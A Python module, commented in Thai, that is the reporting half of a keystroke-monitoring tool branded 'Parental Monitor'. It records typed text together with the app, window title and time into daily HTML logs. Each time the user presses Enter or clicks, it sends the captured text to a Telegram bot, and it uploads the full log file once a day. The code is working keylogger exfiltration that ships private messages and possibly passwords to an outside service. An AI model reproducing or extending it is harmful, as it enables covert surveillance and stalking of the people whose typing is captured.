"""
Reporter Module
===============
ส่งรายงานและแจ้งเตือนผ่าน Telegram, Discord และบันทึก Log ในเครื่อง
(ปรับปรุงใหม่: แจ้งเตือนเมื่อกดส่งข้อความ)
"""

import os
import json
import time
import requests
import html as html_module
from datetime import datetime, timedelta
from collections import defaultdict
import threading
import traceback


class TelegramReporter:
    """ส่งข้อมูลผ่าน Telegram Bot API"""

    API_BASE = "https://api.telegram.org/bot{token}"

    def __init__(self, bot_token, chat_id):
        self.bot_token = bot_token
        self.chat_id = chat_id
        self.api_url = self.API_BASE.format(token=bot_token)

    def send_message(self, text, parse_mode="HTML"):
        """ส่งข้อความ Telegram"""
        try:
            url = f"{self.api_url}/sendMessage"
            payload = {
                "chat_id": self.chat_id,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True,
            }
            resp = requests.post(url, json=payload, timeout=30)
            return resp.status_code == 200
        except Exception as e:
            return False

    def send_document(self, file_path, caption=""):
        """ส่งไฟล์ผ่าน Telegram"""
        try:
            url = f"{self.api_url}/sendDocument"
            with open(file_path, "rb") as f:
                files = {"document": f}
                data = {
                    "chat_id": self.chat_id,
                    "caption": caption,
                }
                resp = requests.post(url, data=data, files=files, timeout=60)
            return resp.status_code == 200
        except Exception:
            return False


class LocalLogger:
    """บันทึก Log ลงไฟล์ในเครื่อง (HTML format)"""

    def __init__(self, log_dir):
        self.log_dir = os.path.abspath(log_dir)
        os.makedirs(self.log_dir, exist_ok=True)

    def _get_log_file(self, date=None):
        """ดึง path ของไฟล์ log สำหรับวันที่กำหนด"""
        if date is None:
            date = datetime.now()
        filename = f"log_{date.strftime('%Y-%m-%d')}.html"
        return os.path.join(self.log_dir, filename)

    def write_entries(self, entries):
        """เขียน entries ลงไฟล์ log HTML"""
        if not entries:
            return

        html_file = self._get_log_file()
        is_new = not os.path.exists(html_file)

        with open(html_file, "a", encoding="utf-8") as f:
            if is_new:
                f.write(self._html_header())
            
            for entry in entries:
                entry_dict = entry.to_dict() if hasattr(entry, 'to_dict') else entry
                f.write(self._entry_to_html(entry_dict))

    def _html_header(self):
        """สร้าง HTML header"""
        today = datetime.now().strftime("%d/%m/%Y")
        return f"""<!DOCTYPE html>
<html lang="th">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Parental Monitor Log - {today}</title>
<style>
* {{ margin: 0; padding: 0; box-sizing: border-box; }}
body {{
    font-family: 'Segoe UI', Tahoma, sans-serif;
    background: #0f0f23;
    color: #e0e0e0;
    padding: 20px;
    line-height: 1.6;
}}
.header {{
    text-align: center;
    padding: 30px;
    background: linear-gradient(135deg, #1a1a2e, #16213e);
    border-radius: 16px;
    margin-bottom: 24px;
    border: 1px solid #2a2a4a;
}}
.header h1 {{
    color: #00d4ff;
    font-size: 24px;
    margin-bottom: 8px;
}}
.header .date {{
    color: #888;
    font-size: 14px;
}}
.entry {{
    background: #1a1a2e;
    border-radius: 12px;
    padding: 16px 20px;
    margin-bottom: 12px;
    border-left: 4px solid #333;
    transition: border-color 0.2s;
}}
.entry:hover {{
    border-left-color: #00d4ff;
}}
.entry-meta {{
    display: flex;
    flex-wrap: wrap;
    gap: 16px;
    margin-bottom: 10px;
    font-size: 13px;
    color: #999;
}}
.entry-meta span {{
    display: flex;
    align-items: center;
    gap: 4px;
}}
.entry-meta .label {{ color: #666; }}
.entry-meta .value {{ color: #ccc; }}
.entry-text {{
    font-family: 'Cascadia Code', 'Fira Code', monospace;
    font-size: 14px;
    background: #0d0d1a;
    padding: 12px 16px;
    border-radius: 8px;
    white-space: pre-wrap;
    word-break: break-all;
    color: #e8e8e8;
    max-height: 200px;
    overflow-y: auto;
}}
.trigger-badge {{
    display: inline-block;
    padding: 2px 8px;
    border-radius: 4px;
    font-size: 11px;
    background: #2a2a4a;
    color: #888;
    margin-left: 8px;
}}
</style>
</head>
<body>
<div class="header">
    <h1>🛡️ Parental Monitor Log</h1>
    <div class="date">📅 {today}</div>
</div>
"""

    def _entry_to_html(self, entry):
        """แปลง entry เป็น HTML block"""
        text_escaped = html_module.escape(entry.get("text", ""))
        trigger = entry.get("trigger", "")
        
        trigger_html = ""
        if trigger:
            trigger_html = f'<span class="trigger-badge">Trigger: {html_module.escape(trigger)}</span>'

        return f"""
<div class="entry">
    <div class="entry-meta">
        <span>🖥️ <span class="label">เครื่อง:</span> <span class="value">{html_module.escape(entry.get('pc_name', 'N/A'))}</span></span>
        <span>📱 <span class="label">แอป:</span> <span class="value">{html_module.escape(entry.get('process_name', 'N/A'))}</span></span>
        <span>🪟 <span class="label">หน้าต่าง:</span> <span class="value">{html_module.escape(entry.get('window_title', 'N/A')[:80])}</span></span>
        <span>⏰ <span class="label">เวลา:</span> <span class="value">{entry.get('start_time_display', 'N/A')}</span></span>
        {trigger_html}
    </div>
    <div class="entry-text">{text_escaped}</div>
</div>
"""

    def cleanup_old_logs(self, max_days=30):
        """ลบ log ที่เก่ากว่าจำนวนวันที่กำหนด"""
        cutoff = datetime.now() - timedelta(days=max_days)
        for filename in os.listdir(self.log_dir):
            filepath = os.path.join(self.log_dir, filename)
            if os.path.isfile(filepath):
                try:
                    # Extract date from filename (log_YYYY-MM-DD.html)
                    date_str = filename.split("_")[1].split(".")[0]
                    file_date = datetime.strptime(date_str, "%Y-%m-%d")
                    if file_date < cutoff:
                        os.remove(filepath)
                except (IndexError, ValueError):
                    pass


class Reporter:
    """ตัวจัดการรายงานกลาง"""

    def __init__(self, config):
        self.config = config
        self.pc_name = config.get("pc_name", "Unknown")

        # Local logger (always on)
        base_dir = config.get("_base_dir", os.path.dirname(os.path.abspath(__file__)))
        log_dir = config.get("log_dir", "logs")
        if not os.path.isabs(log_dir):
            log_dir = os.path.join(base_dir, log_dir)
        self.local_logger = LocalLogger(log_dir)

        # Telegram
        self.telegram = None
        tg_config = config.get("telegram", {})
        if tg_config.get("enabled") and tg_config.get("bot_token") and tg_config.get("chat_id"):
            self.telegram = TelegramReporter(
                tg_config["bot_token"],
                tg_config["chat_id"]
            )

        # Stats
        self.total_entries = 0
        self.app_usage = defaultdict(int)
        self.session_start = datetime.now()

    def log_entries(self, entries):
        """บันทึก entries ลง local log"""
        if entries:
            self.local_logger.write_entries(entries)
            for e in entries:
                entry_dict = e.to_dict() if hasattr(e, 'to_dict') else e
                self.total_entries += 1
                app = entry_dict.get("process_name", "Unknown")
                self.app_usage[app] += entry_dict.get("key_count", 0)

    def send_input_log(self, entry):
        """แจ้งเตือนเมื่อมีการส่งข้อความ (Enter/Click)"""
        # ส่ง Telegram
        if self.telegram:
            msg = self._format_telegram_input(entry)
            threading.Thread(
                target=self.telegram.send_message,
                args=(msg,),
                daemon=True,
            ).start()

    def _format_telegram_input(self, entry):
        """จัดรูปแบบข้อความแจ้งเตือน"""
        entry_dict = entry.to_dict() if hasattr(entry, 'to_dict') else entry
        
        text_preview = entry_dict.get("text", "")
        # ถ้าข้อความยาวเกินไป ตัดทอน
        if len(text_preview) > 2000:
            text_preview = text_preview[:2000] + "..."

        trigger_emoji = "🖱️" if "Click" in str(entry_dict.get("trigger", "")) else "↩️"
        
        return f"""� <b>รายงานการป้อนข้อมูล</b> {trigger_emoji}

📍 <b>เครื่อง:</b> <code>{html_module.escape(entry_dict.get('pc_name', 'N/A'))}</code>
🖥️ <b>แอป:</b> <code>{html_module.escape(entry_dict.get('process_name', 'N/A'))}</code>
🪟 <b>หน้าต่าง:</b> <code>{html_module.escape(entry_dict.get('window_title', 'N/A')[:60])}</code>
⏰ <b>เวลา:</b> {entry_dict.get('end_time_display', 'N/A')}

� <b>ข้อความ:</b>
<pre>{html_module.escape(text_preview)}</pre>"""

    def send_summary(self):
        """ส่งรายงานสรุป"""
        msg = self._format_summary()
        if self.telegram:
            threading.Thread(
                target=self.telegram.send_message,
                args=(msg,),
                daemon=True,
            ).start()

    def _format_summary(self):
        """จัดรูปแบบรายงานสรุป"""
        now = datetime.now()
        uptime = now - self.session_start
        hours = int(uptime.total_seconds() // 3600)
        minutes = int((uptime.total_seconds() % 3600) // 60)

        # Top apps
        top_apps = sorted(self.app_usage.items(), key=lambda x: x[1], reverse=True)[:10]
        app_lines = "\n".join(
            f"  {i+1}. <code>{html_module.escape(app)}</code> ({count} chars)"
            for i, (app, count) in enumerate(top_apps)
        ) if top_apps else "  ไม่มีข้อมูล"

        return f"""📊 <b>รายงานสรุป - Parental Monitor</b>

📍 <b>เครื่อง:</b> <code>{html_module.escape(self.pc_name)}</code>
📅 <b>วันที่:</b> {now.strftime('%d/%m/%Y %H:%M:%S')}
⏱️ <b>ระยะเวลาทำงาน:</b> {hours} ชม. {minutes} นาที

📱 <b>แอปพลิเคชันที่ใช้งานล่าสุด:</b>
{app_lines}

⌨️ <b>จำนวนข้อความที่จับได้:</b> {self.total_entries}

✅ <b>สถานะ:</b> กำลังทำงานปกติ"""

    def send_startup_notification(self):
        """ส่งแจ้งเตือนเมื่อเริ่มทำงาน"""
        now = datetime.now()
        msg = f"""✅ <b>Parental Monitor เริ่มทำงาน</b>

📍 <b>เครื่อง:</b> <code>{html_module.escape(self.pc_name)}</code>
⏰ <b>เวลาเริ่ม:</b> {now.strftime('%d/%m/%Y %H:%M:%S')}
🔒 <b>สถานะ:</b> พร้อมจับข้อความ"""

        if self.telegram:
            self.telegram.send_message(msg)

    def send_daily_report(self):
        """ส่งรายงานประจำวัน พร้อมแนบไฟล์ log"""
        self.send_summary()

        # ส่งไฟล์ HTML log ของวันนี้
        if self.telegram:
            today_log = self.local_logger._get_log_file()
            if os.path.exists(today_log):
                self.telegram.send_document(
                    today_log,
                    caption=f"📋 Log ประจำวัน {datetime.now().strftime('%d/%m/%Y')} - {self.pc_name}"
                )

        # Cleanup old logs
        max_days = self.config.get("max_log_days", 30)
        self.local_logger.cleanup_old_logs(max_days)
